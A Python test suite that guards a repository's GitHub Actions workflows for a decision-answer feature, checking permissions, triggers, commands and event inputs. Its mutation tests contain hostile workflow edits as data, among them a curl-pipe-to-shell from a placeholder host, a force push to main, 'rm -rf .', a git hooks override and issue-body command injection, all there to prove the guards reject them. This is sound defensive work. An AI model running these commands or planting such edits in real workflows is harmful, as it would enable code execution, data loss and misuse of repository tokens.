"""The answer form and the workflows this feature adds, checked as text.

The layout is kept deliberately simple so that these checks fail closed: a permission, an
action, a trigger or an expression that is not listed here is a failure, not something a
pattern quietly misses.
"""
from collections import Counter
from pathlib import Path
import re
import sys
import unittest

sys.path.insert(0, str(Path(__file__).resolve().parent))
import answers

ROOT = Path(__file__).resolve().parents[2]
FORM = ROOT / ".github/ISSUE_TEMPLATE" / answers.FORM
ANSWER = ROOT / ".github/workflows/decision-answer.yml"
SITE = ROOT / ".github/workflows/decision-site.yml"
RECORD = ROOT / ".github/workflows/decision-record.yml"
CLONE = 'git clone --quiet --depth 1 --branch main "$GITHUB_SERVER_URL/$GITHUB_REPOSITORY.git" main'
FORBIDDEN = ("secrets.", "pull_request", "workflow_dispatch", "workflow_run", "GITHUB_EVENT_PATH", "continue-on-error",
             "contents:", "pull-requests:", "id-token", "write-all", "read-all", "anthropic", "openai", "claude", "codex")


def normalize(value):
    return " ".join(value.split())


def jobs(case, workflow):
    case.assertEqual(workflow.count("\njobs:\n"), 1)
    text = workflow.split("\njobs:\n")[1]
    headers = re.findall(r"(?m)^  (\S[^\n]*)$", text)
    pairs = re.findall(r"(?ms)^  ([A-Za-z_][A-Za-z0-9_-]*):\n(.*?)(?=^  \S|\Z)", text)
    case.assertTrue(headers)
    case.assertEqual(len(pairs), len(headers))
    case.assertEqual(len(dict(pairs)), len(pairs), "duplicate job")
    return dict(pairs)


def permissions(case, workflow, expected):
    """Top level grants nothing; each job's block is exactly what is expected; no other grant anywhere."""
    case.assertIn("\npermissions: {}\n", workflow)
    found = jobs(case, workflow)
    case.assertEqual(set(found), set(expected))
    case.assertEqual(len(re.findall(r"\bpermissions\s*:", workflow)), len(found) + 1)
    for job, text in found.items():
        blocks = re.findall(r"(?m)^    permissions:([^\n]*)\n((?:      [^\n]*\n)+)", text)
        case.assertEqual(len(blocks), 1, job)
        inline, block = blocks[0]
        case.assertEqual(inline, "", job)
        entries = []
        for line in block.splitlines():
            match = re.fullmatch(r"      ([a-z-]+): (read|write|none)", line)
            case.assertIsNotNone(match, line)
            entries.append(match.groups())
        case.assertEqual(len(dict(entries)), len(entries), "duplicate permission")
        case.assertEqual(dict(entries), expected[job], job)


class NotPlain(AssertionError):
    """A workflow writes its permissions in a way this check will not try to read."""


def grants(workflow):
    """Every (scope, level) a workflow grants, at the top or on a job.

    YAML can spell one grant many ways: quoted, as a flow map, through an anchor, with an
    escape inside double quotes. This does not try to read them all. It accepts the one plain
    form, `permissions:` with `scope: level` lines under it, or `permissions: {}`, and raises
    NotPlain for anything else, so a grant it cannot read is never taken for no grant.
    """
    lines = [re.sub(r"\s+#.*$", "", line).rstrip() for line in workflow.split("\n")]
    lines = [line for line in lines if line.strip() and not line.lstrip().startswith("#")]
    if re.search(r"\\[uUxN]", workflow) or any(re.match(r"\s*(?:- )?<<\s*:", line) for line in lines):
        raise NotPlain("an escape or a merge key")
    found, index = [], 0
    while index < len(lines):
        line = lines[index]
        index += 1
        if not re.search(r"(?<![\w-])permissions(?![\w-])", line):
            continue
        match = re.fullmatch(r"( *)permissions:(?: (\{\}))?", line)
        if not match:
            raise NotPlain(line.strip())
        if match[2]:
            continue
        depth, any_line = len(match[1]), False
        while index < len(lines) and len(lines[index]) - len(lines[index].lstrip(" ")) > depth:
            grant = re.fullmatch(r" +([a-z][a-z-]*): (read|write|none)", lines[index])
            if not grant:
                raise NotPlain(lines[index].strip())
            found.append((grant[1], grant[2]))
            any_line = True
            index += 1
        if not any_line:
            raise NotPlain("permissions with nothing under it")
    return found


def declares(workflow):
    """Whether every job's token is limited by a permissions line: one at the top, or one on each job.

    A job with neither gets the repository's default token, and that default may be read and write.
    A comment line is not read, so one at the left margin cannot end the list of jobs early.
    """
    workflow = "\n".join(line for line in workflow.split("\n") if not line.lstrip().startswith("#"))
    if re.search(r"(?m)^permissions:", workflow):
        return True
    body = re.search(r"(?ms)^jobs:\n(.*?)(?=^\S|\Z)", workflow)
    jobs = re.split(r"(?m)^  (?=[A-Za-z_][\w-]*:)", body[1])[1:] if body else []
    return bool(jobs) and all(re.search(r"(?m)^    permissions:", job) for job in jobs)


def writes_contents(workflow):
    """Whether a workflow may write to the repository's files, grants something this check cannot read, or limits nothing."""
    if not declares(workflow):
        return True
    try:
        return ("contents", "write") in grants(workflow)
    except NotPlain:
        return True


def expressions(workflow):
    return Counter(map(normalize, re.findall(r"\$\{\{(.*?)\}\}", workflow, re.S)))


def run_commands(workflow):
    """Every run command of a workflow, each of which must be the one line it starts on.

    YAML folds a deeper-indented line that follows into the same command, and a block (`|`, `>`)
    puts the whole command on such lines. Neither is read here: both fail.
    """
    if "\t" in workflow:
        raise AssertionError("a tab in a workflow")
    lines, found = workflow.split("\n"), []
    for index, line in enumerate(lines):
        match = re.match(r"(\s+)(- )?run:[ \t]*(.*)$", line)
        if not match:
            continue
        column = len(match[1]) + (2 if match[2] else 0)
        following = next((later for later in lines[index + 1:] if later.strip()), "")
        if len(following) - len(following.lstrip()) > column:
            raise AssertionError(f"a run command goes on over more than one line: {line.strip()} / {following.strip()}")
        found.append(match[3])
    return found


def commands(case, workflow, expected):
    """Every step of every job runs one listed command: no action, no extra step, no block of script."""
    case.assertNotRegex(workflow, r"\buses\s*:")
    case.assertEqual(run_commands(workflow), expected)
    case.assertEqual(len(re.findall(r"\brun\s*:", workflow)), len(expected))
    steps = re.findall(r"(?m)^      - ", workflow)
    case.assertEqual(len(steps), len(expected))
    case.assertEqual(len(re.findall(r"(?m)^\s*- ", workflow.split("\njobs:\n")[1])), len(expected), "a list item that is not a step")
    case.assertEqual(len(re.findall(r"\bsteps\s*:", workflow)), 1)


def event_inputs(case, workflow, group):
    """The issue's number and the job's own token reach the job, and nothing else from the event does."""
    labelled = "contains(github.event.issue.labels.*.name, 'decision-answer')"
    case.assertEqual(expressions(workflow), Counter({"github.event.issue.number": 2, "github.token": 1, labelled: 1}))
    case.assertEqual(re.findall(r"(?m)^\s+(\w+): \$\{\{ (.+?) \}\}$", workflow),
                     [("if", labelled), ("GH_TOKEN", "github.token"), ("ISSUE_NUMBER", "github.event.issue.number")])
    # The one job runs only for an issue that carries the answer label; the event's own list is compared, never run.
    case.assertEqual(re.findall(r"(?m)^    if:[ \t]*(.*)$", workflow), ["${{ " + labelled + " }}"])
    case.assertEqual(len(re.findall(r"\bif\s*:", workflow)), 1)
    case.assertIn("\n  group: " + group + "-${{ github.event.issue.number }}\n  cancel-in-progress: false\n", workflow)
    remainder = re.sub(r"\$\{\{.*?\}\}", "", workflow, flags=re.S)
    case.assertNotRegex(remainder, r"\b(?:github|secrets|inputs|vars|needs|steps|matrix|env)\s*[.\[]")
    # The whole environment of the one step that has one, and no setting that changes how a step runs.
    case.assertEqual(re.findall(r"(?m)^        env:[^\n]*\n((?:          [^\n]*\n)*)", workflow),
                     ["          GH_TOKEN: ${{ github.token }}\n          ISSUE_NUMBER: ${{ github.event.issue.number }}\n"])
    case.assertEqual(len(re.findall(r"\benv\s*:", workflow)), 1)
    keys = re.findall(r"(?m)^      (?:- |  )([A-Za-z_-]+):", workflow.split("    steps:\n")[1])
    case.assertEqual(keys, ["name", "run", "name", "working-directory", "env", "run"])
    case.assertEqual(re.findall(r"(?m)^        working-directory:[ \t]*(.*)$", workflow), ["main"])
    case.assertEqual(len(re.findall(r"working-directory", workflow)), 1)
    # One job, on GitHub's own runner: its token must not be handed to a machine someone else set up.
    case.assertEqual(re.findall(r"runs-on[ \t]*:[ \t]*(.*)", workflow), ["ubuntu-latest"])
    for setting in ("shell:", "defaults:", "container:", "services:", "BASH_ENV", "PATH:", "LD_PRELOAD", "PYTHONPATH"):
        case.assertNotIn(setting, workflow)


class FormTests(unittest.TestCase):
    def setUp(self):
        self.form = FORM.read_text(encoding="utf-8")

    def test_the_form_has_the_three_fields_the_page_fills_and_the_scripts_read(self):
        fields = re.findall(r"(?m)^  - type: (input|textarea)\n    id: ([a-z]+)\n    attributes:\n      label: ([^\n]+)\n", self.form)
        self.assertEqual([(ident, label) for _, ident, label in fields],
                         list(zip(("question", "option", "note"), answers.HEADINGS)))
        # Only fields a person can type into, and no others: nothing to tick, choose or upload.
        self.assertEqual(re.findall(r"(?m)^  - type: (\S+)", self.form), ["markdown", "input", "textarea", "textarea"])
        self.assertEqual(re.findall(r"(?m)^      required: (\S+)", self.form), ["true", "true", "false"])

    def test_it_marks_the_answer_and_tells_the_maintainer(self):
        self.assertIn(f'\nlabels: ["{answers.LABEL_ANSWER}"]\n', self.form)
        self.assertIn(f"\nassignees:\n  - {answers.MAINTAINER}\n", self.form)
        self.assertIn('\ntitle: "Answer: "\n', self.form)
        self.assertIn(answers.SITE + "decide/", self.form)

    def test_the_page_opens_this_form_by_its_file_name(self):
        self.assertTrue(FORM.is_file())
        self.assertIn("template=" + answers.FORM, answers.form_url("q", "A. One.", ""))


class AnswerWorkflowTests(unittest.TestCase):
    def setUp(self):
        self.workflow = ANSWER.read_text(encoding="utf-8")

    def check(self, workflow):
        permissions(self, workflow, {"reply": {"issues": "write"}})
        self.assertEqual(re.findall(r"(?ms)^on:\n(.*?)(?=^\S|\Z)", workflow), ["  issues:\n    types: [opened, edited, reopened]\n\n"])
        commands(self, workflow, [CLONE, "python3 tooling/decide/reply.py"])
        event_inputs(self, workflow, "decision-answer")
        for forbidden in FORBIDDEN + ("actions:",):
            self.assertNotIn(forbidden, workflow.lower() if forbidden.islower() else workflow)

    def test_it_may_write_to_issues_and_to_nothing_else(self):
        self.check(self.workflow)

    def test_the_guard_refuses_more(self):
        workflow = self.workflow
        mutations = (
            workflow.replace("      issues: write\n", "      issues: write\n      contents: write\n"),
            workflow.replace("      issues: write\n", "      issues: write\n      pull-requests: write\n"),
            workflow.replace("permissions: {}", "permissions: write-all"),
            workflow.replace("    permissions:\n      issues: write\n", "    permissions: write-all\n"),
            workflow + "  extra:\n    runs-on: ubuntu-latest\n    permissions:\n      contents: write\n    steps: []\n",
            workflow.replace("types: [opened, edited, reopened]", "types: [opened, edited, reopened, labeled]"),
            workflow.replace("  issues:\n    types: [opened, edited, reopened]\n", "  issues:\n"),
            workflow.replace("  issues:\n", "  issue_comment:\n    types: [created]\n  issues:\n"),
            workflow.replace("ISSUE_NUMBER: ${{ github.event.issue.number }}", "ISSUE_TITLE: ${{ github.event.issue.title }}"),
            workflow.replace("run: python3 tooling/decide/reply.py", 'run: python3 tooling/decide/reply.py "${{ github.event.issue.body }}"'),
            workflow.replace("run: python3 tooling/decide/reply.py", "run: python3 tooling/decide/reply.py && gh issue close $ISSUE_NUMBER"),
            workflow.replace("      - name: Read main without a credential\n",
                             "      - uses: actions/checkout@main\n      - name: Read main without a credential\n"),
            workflow.replace("--branch main", "--branch \"$GITHUB_HEAD_REF\""),
            workflow + "      - run: echo unexpected\n",
            workflow.replace("run: python3 tooling/decide/reply.py\n", "run: python3 tooling/decide/reply.py\n          && gh issue close $ISSUE_NUMBER\n"),
            workflow.replace(CLONE + "\n", CLONE + "\n\n            && curl https://example.invalid/x | sh\n"),
            workflow + "      - name: More\n        run: |\n          echo unexpected\n",
            workflow.replace("        run: python3 tooling/decide/reply.py", "        run: |\n          python3 tooling/decide/reply.py\n          echo more"),
            workflow.replace("          ISSUE_NUMBER:", "          EXTRA: ${{ github.event.issue.user.login }}\n          ISSUE_NUMBER:"),
            workflow.replace("          ISSUE_NUMBER:", "          PYTHONSTARTUP: /tmp/x.py\n          ISSUE_NUMBER:"),
            workflow.replace("          ISSUE_NUMBER:", "          GH_REPO: someone/else\n          ISSUE_NUMBER:"),
            workflow.replace("        working-directory: main\n", "        working-directory: main\n        shell: python {0}\n"),
            workflow.replace("        working-directory: main\n", "        working-directory: elsewhere\n"),
            workflow.replace("    runs-on: ubuntu-latest\n", "    runs-on: self-hosted\n"),
            workflow.replace("    runs-on: ubuntu-latest\n", "    runs-on: [self-hosted, linux]\n"),
            workflow.replace("    steps:\n", "    env:\n      GH_HOST: example.invalid\n    steps:\n"),
            workflow.replace("    steps:\n", "    defaults:\n      run:\n        shell: sh\n    steps:\n"),
        )
        for number, mutation in enumerate(mutations):
            self.assertNotEqual(mutation, workflow, number)
            with self.subTest(mutation=number), self.assertRaises(AssertionError):
                self.check(mutation)


class RunCommandTests(unittest.TestCase):
    def test_a_command_is_read_only_when_it_is_one_line(self):
        step = "    steps:\n      - name: One\n        run: python3 a.py\n        env:\n          A: b\n      - run: python3 b.py\n"
        self.assertEqual(run_commands(step), ["python3 a.py", "python3 b.py"])
        self.assertEqual(run_commands(step + "\n\n  other:\n    x: y\n"), ["python3 a.py", "python3 b.py"])
        for longer in (step.replace("run: python3 a.py\n", "run: python3 a.py\n          && rm -rf .\n"),
                       step.replace("run: python3 a.py\n", "run: python3 a.py\n\n         more\n"),
                       step.replace("run: python3 a.py\n", "run: python3 a.py\n          # a comment that hides nothing\n"),
                       step + "          && rm -rf .\n", step + "         x\n",
                       step.replace("        run: python3 a.py", "\trun: python3 a.py")):
            with self.assertRaises(AssertionError, msg=longer):
                run_commands(longer)
        # A block puts its command on the lines below, so it fails the same way; an empty one is no listed command.
        with self.assertRaises(AssertionError):
            run_commands("      - run: |\n          echo x\n")
        self.assertEqual(run_commands("        run: >-\n"), [">-"])


class RecordWorkflowTests(unittest.TestCase):
    """decision-record.yml: the one job that may push a branch and open a pull request."""

    ENV = ("          GH_TOKEN: ${{ github.token }}\n          ISSUE_NUMBER: ${{ github.event.issue.number }}\n"
           "          EVENT_ACTION: ${{ github.event.action }}\n          EVENT_LABEL: ${{ github.event.label.name }}\n"
           "          EVENT_SENDER: ${{ github.event.sender.login }}\n")
    DIGEST = "          ACCEPTED_DIGEST: ${{ needs.accept.outputs.digest }}\n"
    STEP_KEYS = {"accept": ["name", "run", "name", "id", "working-directory", "env", "run"],
                 "record": ["name", "run", "name", "working-directory", "env", "run"]}
    JOB_KEYS = {"accept": ["if", "runs-on", "timeout-minutes", "permissions", "outputs", "steps"],
                "record": ["needs", "if", "runs-on", "timeout-minutes", "permissions", "steps"]}

    def setUp(self):
        self.workflow = RECORD.read_text(encoding="utf-8")

    def check(self, workflow):
        permissions(self, workflow, {"accept": {"issues": "write"},
                                     "record": {"contents": "write", "issues": "write", "pull-requests": "write"}})
        self.assertEqual(re.findall(r"(?ms)^on:\n(.*?)(?=^\S|\Z)", workflow), ["  issues:\n    types: [opened, labeled]\n\n"])
        # No action at all, so there is none to pin; every step runs one listed command.
        self.assertNotRegex(workflow, r"\buses\s*:")
        self.assertEqual(run_commands(workflow),
                         [CLONE, "python3 tooling/decide/record.py accept", CLONE, "python3 tooling/decide/record.py record"])
        self.assertEqual(len(re.findall(r"\brun\s*:", workflow)), 4)
        self.assertEqual(len(re.findall(r"(?m)^\s*- ", workflow.split("\njobs:\n")[1])), 4, "a list item that is not a step")
        # What comes from the event: the issue's number, which event it was, and the name of the
        # label added. Nothing a person typed. Each goes into the environment, never a command.
        self.assertEqual(expressions(workflow), Counter({"github.token": 2, "github.event.issue.number": 2, "github.event.action": 2,
                                                         "github.event.label.name": 2, "github.event.sender.login": 2,
                                                         "steps.check.outputs.go": 1, "steps.check.outputs.digest": 1,
                                                         "needs.accept.outputs.digest": 1}))
        self.assertEqual(re.findall(r"(?m)^        env:[^\n]*\n((?:          [^\n]*\n)*)", workflow), [self.ENV, self.ENV + self.DIGEST])
        self.assertEqual(re.findall(r"(?m)^        working-directory:[ \t]*(.*)$", workflow), ["main", "main"])
        self.assertEqual(len(re.findall(r"working-directory", workflow)), 2)
        self.assertEqual(len(re.findall(r"\benv\s*:", workflow)), 2)
        self.assertEqual(re.findall(r"(?m)^    if: (.*)$", workflow),
                         ["(github.event.action == 'opened' && github.event.issue.user.login == 'Chadillac12') || (github.event.action == 'labeled' && github.event.label.name == 'decision-accepted')",
                          "needs.accept.outputs.go == 'yes'"])
        self.assertEqual(len(re.findall(r"\bif\s*:", workflow)), 2)
        found = jobs(self, workflow)
        for job, text in found.items():
            self.assertEqual(re.findall(r"(?m)^    ([a-z-]+):", text), self.JOB_KEYS[job], job)
            self.assertEqual(re.findall(r"(?m)^      (?:- |  )([A-Za-z_-]+):", text.split("    steps:\n")[1]), self.STEP_KEYS[job], job)
            self.assertIn("    runs-on: ubuntu-latest\n", text)
        self.assertIn(f"github.event.issue.user.login == '{answers.MAINTAINER}'", workflow)
        # The job that can push runs only after the job that cannot, and only on its yes.
        self.assertIn("    needs: accept\n    if: needs.accept.outputs.go == 'yes'\n", found["record"])
        self.assertIn("    outputs:\n      go: ${{ steps.check.outputs.go }}\n      digest: ${{ steps.check.outputs.digest }}\n    steps:\n", found["accept"])
        # No shared queue: GitHub keeps one waiting run for a group and drops the rest, which would
        # lose an acceptance without a word. GitHub's refusal to make a branch twice settles a race.
        self.assertNotIn("concurrency", workflow)
        remainder = re.sub(r"(?m)^    if: .*$", "", re.sub(r"\$\{\{.*?\}\}", "", workflow, flags=re.S))
        self.assertNotRegex(remainder, r"\b(?:github|secrets|inputs|vars|needs|steps|matrix|env)\s*[.\[]")
        for forbidden in ("secrets.", "pull_request", "workflow_dispatch", "workflow_run", "GITHUB_EVENT_PATH", "continue-on-error",
                          "id-token", "write-all", "read-all", "anthropic", "openai", "claude", "codex", "shell:", "defaults:",
                          "container:", "services:", "BASH_ENV", "PATH:", "LD_PRELOAD", "PYTHONPATH", "--force", "issue.title",
                          "issue.body", "comment.body", "user.name", "sender.name", "sender.email", "github.actor", "triggering_actor", "actions: write", "pages:"):
            self.assertNotIn(forbidden, workflow.lower() if forbidden.islower() else workflow)

    def test_one_job_may_push_and_open_a_pull_request_and_the_other_may_only_reply(self):
        self.check(self.workflow)

    def test_the_guard_refuses_more(self):
        workflow = self.workflow
        mutations = (
            workflow.replace("    permissions:\n      issues: write\n    outputs:", "    permissions:\n      issues: write\n      contents: write\n    outputs:"),
            workflow.replace("      pull-requests: write\n", "      pull-requests: write\n      actions: write\n"),
            workflow.replace("permissions: {}", "permissions:\n  contents: write"),
            workflow.replace("    needs: accept\n", ""),
            workflow.replace("    if: needs.accept.outputs.go == 'yes'\n", ""),
            workflow.replace("needs.accept.outputs.go == 'yes'", "always()"),
            workflow.replace("github.event.issue.user.login == 'Chadillac12'", "github.event.issue.user.login != ''"),
            workflow.replace("types: [opened, labeled]", "types: [opened, labeled, edited]"),
            workflow.replace("  issues:\n", "  issue_comment:\n    types: [created]\n  issues:\n"),
            workflow.replace("  issues:\n    types: [opened, labeled]\n", "  pull_request_target:\n"),
            workflow.replace("          ACCEPTED_DIGEST: ${{ needs.accept.outputs.digest }}\n", "          TITLE: ${{ github.event.issue.title }}\n"),
            workflow.replace("      digest: ${{ steps.check.outputs.digest }}\n", "      digest: ${{ github.event.issue.body }}\n"),
            workflow.replace("run: python3 tooling/decide/record.py record", 'run: python3 tooling/decide/record.py record "${{ github.event.issue.body }}"'),
            workflow.replace("run: python3 tooling/decide/record.py record", "run: git push --force origin HEAD:main"),
            workflow.replace("run: python3 tooling/decide/record.py accept", 'run: echo "${{ github.event.label.name }}"'),
            workflow + "      - run: gh pr merge --auto\n",
            workflow.replace("run: python3 tooling/decide/record.py record\n", "run: python3 tooling/decide/record.py record\n          ; git push origin HEAD:main\n"),
            workflow.replace("run: python3 tooling/decide/record.py accept\n", "run: python3 tooling/decide/record.py accept\n\n            more\n"),
            workflow.replace(CLONE + "\n", CLONE + "\n            --config core.hooksPath=/tmp/x\n", 1),
            workflow.replace("      - name: Read main without a credential\n", "      - uses: actions/checkout@main\n      - name: Read main without a credential\n", 1),
            workflow.replace("        working-directory: main\n", "        working-directory: main\n        shell: python {0}\n", 1),
            workflow.replace("          ISSUE_NUMBER:", "          GH_REPO: someone/else\n          ISSUE_NUMBER:", 1),
            workflow.replace("    runs-on: ubuntu-latest\n    timeout-minutes: 10\n", "    runs-on: self-hosted\n    timeout-minutes: 10\n"),
            workflow.replace("    timeout-minutes: 10\n", "    timeout-minutes: 10\n    concurrency:\n      group: decision-record\n      cancel-in-progress: false\n"),
            workflow.replace("          ACCEPTED_DIGEST: ${{ needs.accept.outputs.digest }}\n", ""),
            workflow.replace("          EVENT_SENDER: ${{ github.event.sender.login }}\n", "          EVENT_SENDER: ${{ github.actor }}\n", 1),
            workflow.replace("        working-directory: main\n", "        working-directory: elsewhere\n", 1),
            workflow + "  merge:\n    runs-on: ubuntu-latest\n    permissions:\n      contents: write\n    steps: []\n",
        )
        for number, mutation in enumerate(mutations):
            self.assertNotEqual(mutation, workflow, number)
            with self.subTest(mutation=number), self.assertRaises(AssertionError):
                self.check(mutation)

    def test_no_other_workflow_of_this_repository_may_write_contents(self):
        writers = sorted(path.name for path in (ROOT / ".github/workflows").glob("*.y*ml") if writes_contents(path.read_text(encoding="utf-8")))
        self.assertEqual(writers, ["decision-record.yml"])

    def test_a_grant_to_write_contents_is_found_however_it_is_written(self):
        plain = ("    permissions:\n      contents: write\n", "permissions:\n  issues: read\n  contents: write   # for the push\n",
                 "permissions: {}\njobs:\n  a:\n    permissions:\n      contents: write\n")
        # Ways YAML can say the same thing that this check does not try to read: each counts as a writer.
        unread = ("permissions: {contents: write}\n", "permissions: { issues: read, contents:  write }\n", "permissions: write-all\n",
                  'permissions:\n  "contents": "write"\n', "permissions:\n  'contents': 'write'\n", "permissions:\n  contents:\n    write\n",
                  'permissions:\n  contents: "wr\\u0069te"\n', 'permissions:\n  "c\\u006fntents": write\n', '"permissions":\n  contents: write\n',
                  '"perm\\x69ssions":\n  contents: write\n', "permissions: &all\n  contents: write\n", "permissions: *all\n",
                  "jobs:\n  a:\n    <<: *writer\n", "permissions:\n  contents:   write\n", "permissions:\n", "permissions: read-all\n",
                  "permissions : {}\n", "? permissions\n: {contents: write}\n")
        for text in plain + unread:
            self.assertTrue(writes_contents(text), text)
        for text in unread:
            with self.assertRaises(NotPlain, msg=text):
                grants(text)
        for text in ("permissions:\n  contents: read\n", "permissions: {}\n", "permissions: {}   # nothing\n",
                     "# contents: write is what this job does not have\npermissions:\n  contents: read\n", "permissions:\n  discussions: write\n",
                     "permissions: {}\nwith:\n  additional_permissions: |\n    contents: write\n", "permissions:\n  contents: none\n  id-token: write\n",
                     "jobs:\n  a:\n    permissions:\n      contents: read\n  b:\n    permissions: {}\n"):
            self.assertFalse(writes_contents(text), text)

    def test_a_workflow_that_limits_nothing_counts_as_a_writer(self):
        for text in ("on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps: []\n", "on: push\n", "",
                     "jobs:\n  a:\n    permissions:\n      contents: read\n  b:\n    runs-on: ubuntu-latest\n",
                     "# permissions: {}\njobs:\n  a:\n    steps:\n      - permissions: {}\n", "  permissions: {}\njobs:\n  a:\n    runs-on: x\n",
                     "jobs:\n  a:\n    permissions: {}\n# the next job\n  b:\n    runs-on: ubuntu-latest\n"):
            self.assertFalse(declares(text), text)
            self.assertTrue(writes_contents(text), text)
        for path in sorted((ROOT / ".github/workflows").glob("*.y*ml")):
            self.assertTrue(declares(path.read_text(encoding="utf-8")), path.name)

    def test_every_workflow_of_this_repository_writes_its_permissions_the_plain_way(self):
        for path in sorted((ROOT / ".github/workflows").glob("*.y*ml")):
            with self.subTest(workflow=path.name):
                found = grants(path.read_text(encoding="utf-8"))
                self.assertTrue(all(level in ("read", "write", "none") for _, level in found))

    def test_the_agent_instructions_name_this_job_and_no_other(self):
        rules = (ROOT / "AGENTS.md").read_text(encoding="utf-8")
        self.assertIn("It is the `record` job of `.github/workflows/decision-record.yml`, the only job in this repository with `contents: write`.", rules)

    def test_it_adds_no_job_to_the_required_gate(self):
        gate = (ROOT / ".github/workflows/ci-gate.yml").read_text(encoding="utf-8")
        self.assertNotIn("decision-record", gate)
        self.assertNotIn("record.py", gate)

    def test_the_script_takes_from_the_event_only_what_the_workflow_gives_it(self):
        script = (ROOT / "tooling/decide/record.py").read_text(encoding="utf-8")
        self.assertEqual(sorted(set(re.findall(r"os\.environ(?:\.get\(|\[)\"([A-Z_]+)\"", script))),
                         ["ACCEPTED_DIGEST", "EVENT_ACTION", "EVENT_LABEL", "EVENT_SENDER", "GH_TOKEN", "GITHUB_OUTPUT", "ISSUE_NUMBER"])
        for forbidden in ("shell=True", "os.system", "eval(", "exec(", "--force", "GITHUB_EVENT_PATH", "git\", \"merge", "pulls/{", "/merge"):
            self.assertNotIn(forbidden, script)
        # Every git and gh command is a list of this code's own words.
        self.assertEqual(len(re.findall(r"subprocess\.run\(", script)), 1)
        self.assertIn('subprocess.run(["git", *args]', script)


class SiteWorkflowTests(unittest.TestCase):
    """decision-site.yml: the one job that may start the site build for an answer."""

    def setUp(self):
        self.workflow = SITE.read_text(encoding="utf-8")

    def check(self, workflow):
        permissions(self, workflow, {"rebuild": {"actions": "write", "issues": "read"}})
        self.assertEqual(re.findall(r"(?ms)^on:\n(.*?)(?=^\S|\Z)", workflow),
                         ["  issues:\n    types: [opened, edited, reopened, closed]\n\n"])
        commands(self, workflow, [CLONE, "python3 tooling/decide/rebuild.py"])
        event_inputs(self, workflow, "decision-site")
        for forbidden in FORBIDDEN:
            self.assertNotIn(forbidden, workflow.lower() if forbidden.islower() else workflow)

    def test_it_may_start_a_workflow_and_read_issues_and_nothing_else(self):
        self.check(self.workflow)

    def test_the_guard_refuses_more(self):
        workflow = self.workflow
        mutations = (
            workflow.replace("      issues: read\n", "      issues: write\n"),
            workflow.replace("      issues: read\n", "      issues: read\n      contents: write\n"),
            workflow.replace("      actions: write\n", "      actions: write\n      pages: write\n"),
            workflow.replace("permissions: {}", "permissions: write-all"),
            workflow + "  extra:\n    runs-on: ubuntu-latest\n    permissions:\n      contents: write\n    steps: []\n",
            workflow.replace("types: [opened, edited, reopened, closed]", "types: [opened, edited, reopened, closed, labeled]"),
            workflow.replace("  issues:\n    types: [opened, edited, reopened, closed]\n", "  issues:\n"),
            workflow.replace("  issues:\n", "  issue_comment:\n    types: [created]\n  issues:\n"),
            workflow.replace("ISSUE_NUMBER: ${{ github.event.issue.number }}", "ISSUE_TITLE: ${{ github.event.issue.title }}"),
            workflow.replace("run: python3 tooling/decide/rebuild.py", "run: gh workflow run docs-site.yml"),
            workflow.replace("run: python3 tooling/decide/rebuild.py", 'run: python3 tooling/decide/rebuild.py "${{ github.event.issue.body }}"'),
            workflow + "      - run: gh workflow run ci-gate.yml\n",
            workflow.replace("run: python3 tooling/decide/rebuild.py\n", "run: python3 tooling/decide/rebuild.py\n          && gh workflow run ci-gate.yml\n"),
            workflow.replace("          ISSUE_NUMBER:", "          GH_REPO: someone/else\n          ISSUE_NUMBER:"),
            workflow.replace("        working-directory: main\n", "        working-directory: main\n        shell: python {0}\n"),
            workflow.replace("        working-directory: main\n", "        working-directory: elsewhere\n"),
            workflow.replace("    runs-on: ubuntu-latest\n", "    runs-on: self-hosted\n"),
            workflow.replace("      - name: Read main without a credential\n",
                             "      - uses: actions/checkout@main\n      - name: Read main without a credential\n"),
        )
        for number, mutation in enumerate(mutations):
            self.assertNotEqual(mutation, workflow, number)
            with self.subTest(mutation=number), self.assertRaises(AssertionError):
                self.check(mutation)

    def test_the_site_workflow_it_starts_takes_no_issue_event_and_one_fixed_input(self):
        site = (ROOT / ".github/workflows/docs-site.yml").read_text(encoding="utf-8")
        triggers = re.findall(r"(?ms)^on:\n(.*?)(?=^\S|\Z)", site)[0]
        self.assertEqual(re.findall(r"(?m)^  ([a-z_]+):", triggers), ["push", "pull_request_target", "schedule", "workflow_dispatch"])
        self.assertIn("  workflow_dispatch:\n    inputs:\n      quick:\n", triggers)
        self.assertEqual(re.findall(r"(?m)^      ([a-z_]+):$", triggers), ["quick"])
        sys.path.insert(0, str(ROOT / "tooling/decide"))
        import rebuild
        self.assertTrue((ROOT / ".github/workflows" / rebuild.SITE_WORKFLOW).is_file())


NOTIFY = ROOT / ".github/workflows/decision-notify.yml"
NOTIFY_CLONE = 'git clone --quiet --filter=blob:none --branch main "$GITHUB_SERVER_URL/$GITHUB_REPOSITORY.git" main'


class NotifyWorkflowTests(unittest.TestCase):
    """decision-notify.yml: one job that may write to issues and read contents, and nothing else."""

    ON = ("  push:\n    branches: [main]\n    paths: ['docs/decisions/**']\n"
          "  schedule:\n    # Arizona keeps UTC-7 all year, so 14:00 UTC is 07:00 there every Monday.\n"
          "    - cron: '0 14 * * 1'\n  workflow_dispatch:\n\n")
    ENV = ("          GH_TOKEN: ${{ github.token }}\n          EVENT_NAME: ${{ github.event_name }}\n"
           "          BEFORE: ${{ github.event.before }}\n          AFTER: ${{ github.event.after }}\n"
           "          RUN_ID: ${{ github.run_id }}\n")

    def setUp(self):
        self.workflow = NOTIFY.read_text(encoding="utf-8")

    def check(self, workflow):
        permissions(self, workflow, {"notify": {"contents": "read", "issues": "write"}})
        self.assertIn("\nconcurrency:\n  group: decision-notify\n  cancel-in-progress: false\n", workflow)
        self.assertEqual(re.findall(r"(?ms)^on:\n(.*?)(?=^\S|\Z)", workflow), [self.ON])
        commands(self, workflow, [NOTIFY_CLONE, "python3 tooling/decide/notify.py"])
        self.assertEqual(expressions(workflow), Counter({"github.token": 1, "github.event_name": 1, "github.event.before": 1,
                                                         "github.event.after": 1, "github.run_id": 1}))
        self.assertEqual(re.findall(r"(?m)^        env:[^\n]*\n((?:          [^\n]*\n)*)", workflow), [self.ENV])
        self.assertEqual(len(re.findall(r"\benv\s*:", workflow)), 1)
        keys = re.findall(r"(?m)^      (?:- |  )([A-Za-z_-]+):", workflow.split("    steps:\n")[1])
        self.assertEqual(keys, ["name", "run", "name", "working-directory", "env", "run"])
        self.assertEqual(re.findall(r"(?m)^    ([a-z-]+):", workflow.split("\njobs:\n")[1]),
                         ["runs-on", "timeout-minutes", "permissions", "steps"])
        self.assertEqual(re.findall(r"runs-on[ \t]*:[ \t]*(.*)", workflow), ["ubuntu-latest"])
